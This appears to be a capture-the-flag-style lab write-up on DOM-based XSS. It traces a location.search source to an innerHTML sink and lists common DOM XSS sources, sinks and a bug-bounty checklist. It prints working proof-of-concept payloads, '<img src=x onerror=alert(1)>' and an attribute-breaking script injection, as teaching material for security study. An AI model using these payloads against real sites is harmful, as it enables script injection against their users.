## Lab Information

- **Type:** DOM-based XSS
    
- **Source:** `location.search`
    
- **Sink:** `innerHTML`
    
- **Context:** HTML
    
- **Injection Point:** `search` parameter
    
- **Goal:** Execute `alert(1)`
    

---

# 1. Lab Description

The application contains a **DOM-based Cross-Site Scripting vulnerability** in the search functionality.

The client-side JavaScript takes attacker-controlled data from:

```javascript
location.search
```

and assigns it to the `innerHTML` property of a `<div>`.

Because `innerHTML` parses the supplied value as HTML, an attacker can inject an HTML element containing an executable event handler.

---

# 2. Identify the Source

The attacker controls the `search` parameter through the URL:

```text
/?search=USER_INPUT
```

The JavaScript obtains the value from:

```javascript
window.location.search
```

Therefore:

```text
URL
 ↓
location.search
 ↓
search parameter
```

This is the **DOM XSS source**.

---

# 3. Identify the Sink

The vulnerable operation is:

```javascript
element.innerHTML = search
```

`innerHTML` parses the assigned value as HTML and inserts the resulting elements into the DOM.

The data flow is therefore:

```text
location.search
      ↓
search value
      ↓
innerHTML
      ↓
DOM
```

---

# 4. Why `innerHTML` Is Dangerous

Consider:

```javascript
element.innerHTML = userInput;
```

If:

```text
userInput = <h1>Hello</h1>
```

the browser creates:

```html
<h1>Hello</h1>
```

Therefore, the input is not treated as plain text.

The browser interprets it as HTML.

This creates an XSS risk when attacker-controlled HTML can contain an executable behavior.

---

# 5. Important Difference: `innerHTML` and `<script>`

A common misconception is:

```html
<script>alert(1)</script>
```

will always execute when assigned through `innerHTML`.

In modern browsers, scripts inserted through `innerHTML` generally **do not execute automatically**.

Therefore, for this type of DOM XSS, an event-handler-based HTML element can be more appropriate.

---

# 6. Successful Payload

The successful payload was:

```html
<img src=x onerror=alert(1)>
```

Used through the `search` parameter:

```text
/?search=<img src=x onerror=alert(1)>
```

---

# 7. How the Payload Works

The injected HTML is:

```html
<img src=x onerror=alert(1)>
```

It contains three important parts.

### `<img>`

Creates an image element:

```html
<img>
```

### `src=x`

The browser attempts to load:

```text
x
```

Because this is not a valid/available image resource in the lab context, the image fails to load.

### `onerror`

The `onerror` event executes when the image fails to load:

```html
onerror=alert(1)
```

Therefore:

```text
<img>
   ↓
Image loading fails
   ↓
onerror fires
   ↓
alert(1)
```

---

# 8. Complete Attack Flow

```text
/?search=<img src=x onerror=alert(1)>
             ↓
      location.search
             ↓
       search parameter
             ↓
        innerHTML
             ↓
      Browser parses HTML
             ↓
        <img> created
             ↓
       Image fails
             ↓
       onerror fires
             ↓
          alert(1)
```

---

# 9. Source → Sink Analysis

This is the most important part of the lab.

```text
SOURCE
location.search
      ↓
      ↓
DATA FLOW
      ↓
      ↓
SINK
element.innerHTML
      ↓
      ↓
HTML parsing
      ↓
      ↓
XSS
```

When hunting DOM XSS, this is the pattern you should look for.

---

# 10. DOM XSS Methodology

## Step 1 — Find the Source

Look for:

```javascript
location.search
location.hash
location.href
document.URL
document.referrer
window.name
```

---

## Step 2 — Trace the Value

Ask:

```text
Can I control it?
      ↓
Where does it go?
      ↓
Is it transformed?
      ↓
Does it reach a dangerous sink?
```

---

## Step 3 — Identify the Sink

Look for:

```javascript
innerHTML
outerHTML
document.write()
insertAdjacentHTML()
```

or JavaScript execution sinks such as:

```javascript
eval()
setTimeout()
setInterval()
```

---

## Step 4 — Determine the Context

For `innerHTML`, determine whether your input becomes:

```html
HTML element
HTML attribute
text
```

In this lab, the input becomes HTML.

---

## Step 5 — Choose an Appropriate Payload

Because HTML is parsed by `innerHTML`, the successful payload uses an HTML element with an event handler:

```html
<img src=x onerror=alert(1)>
```

---

# 11. Why `alert(1)` Alone Doesn't Work

If you submit:

```text
?search=alert(1)
```

the browser receives:

```text
alert(1)
```

as HTML text.

It does not automatically execute it as JavaScript.

You need an HTML element that causes JavaScript execution.

---

# 12. Why `<img onerror>` Works

The payload combines:

```text
HTML element
+
Browser event
+
JavaScript
```

Specifically:

```html
<img src=x onerror=alert(1)>
```

The browser parses the element, attempts to load `x`, encounters an error, and executes the event handler.

---

# 13. `document.write()` vs `innerHTML`

You have now seen two DOM XSS labs with different sinks.

### `document.write()`

```javascript
document.write(userInput)
```

The payload was:

```html
"><script>alert(1)</script>
```

Because the input was inserted into an existing HTML attribute, we needed to escape that context first.

---

### `innerHTML`

```javascript
element.innerHTML = userInput
```

The input is directly interpreted as HTML.

Therefore the successful payload was:

```html
<img src=x onerror=alert(1)>
```

### Important lesson

**The sink determines the attack strategy.**

Do not memorize one payload and use it everywhere.

---

# 14. Bug Bounty Methodology

When you find:

```javascript
element.innerHTML = VALUE
```

ask:

1. Can I control `VALUE`?
    
2. Where does `VALUE` originate?
    
3. Is it URL-controlled?
    
4. Is it sanitized?
    
5. Is HTML parsed?
    
6. Are event handlers allowed?
    
7. Are dangerous elements removed?
    
8. Is there a CSP?
    
9. Does the behavior differ between browsers?
    

---

# 15. Useful DOM XSS Sources

Keep this list in your notes:

```javascript
location.search
location.hash
location.href
location.pathname
document.URL
document.documentURI
document.referrer
window.name
postMessage data
```

---

# 16. Important DOM XSS Sinks

### HTML sinks

```javascript
innerHTML
outerHTML
document.write()
document.writeln()
insertAdjacentHTML()
```

### JavaScript execution sinks

```javascript
eval()
Function()
setTimeout()
setInterval()
```

---

# 17. Common Mistakes

### Mistake 1 — Treating DOM XSS as reflected XSS

DOM XSS can happen entirely inside the browser.

The key question is:

> Where does the data flow after the page loads?

---

### Mistake 2 — Only searching for `alert`

Finding:

```javascript
alert()
```

is not enough.

You need to identify the:

```text
Source → Data Flow → Sink
```

---

### Mistake 3 — Using `<script>` everywhere

For `innerHTML`, injected `<script>` elements generally don't execute automatically.

An event-handler-based payload can instead demonstrate execution when the relevant event fires.

---

# 18. Lab Checklist

-  Identify DOM XSS
    
-  Identify `location.search`
    
-  Identify `innerHTML`
    
-  Trace source → sink
    
-  Identify HTML parsing
    
-  Understand why plain `alert(1)` doesn't execute
    
-  Use an HTML element
    
-  Trigger an event handler
    
-  Execute `alert(1)`
    

---

# 19. Final Payload

```html
<img src=x onerror=alert(1)>
```

---

# 20. Key Takeaways

> **DOM XSS occurs when attacker-controlled data reaches a dangerous client-side sink without safe handling.**

For this lab:

```text
Source:
location.search

        ↓

Sink:
innerHTML

        ↓

Context:
HTML

        ↓

Payload:
<img src=x onerror=alert(1)>

        ↓

JavaScript execution
```

The main skill to build is not memorizing:

```text
<img src=x onerror=alert(1)>
```

but learning to recognize:

```text
SOURCE
  ↓
DATA FLOW
  ↓
SINK
  ↓
CONTEXT
  ↓
CONTEXT-SPECIFIC PAYLOAD
```

That methodology transfers directly to real-world DOM XSS hunting.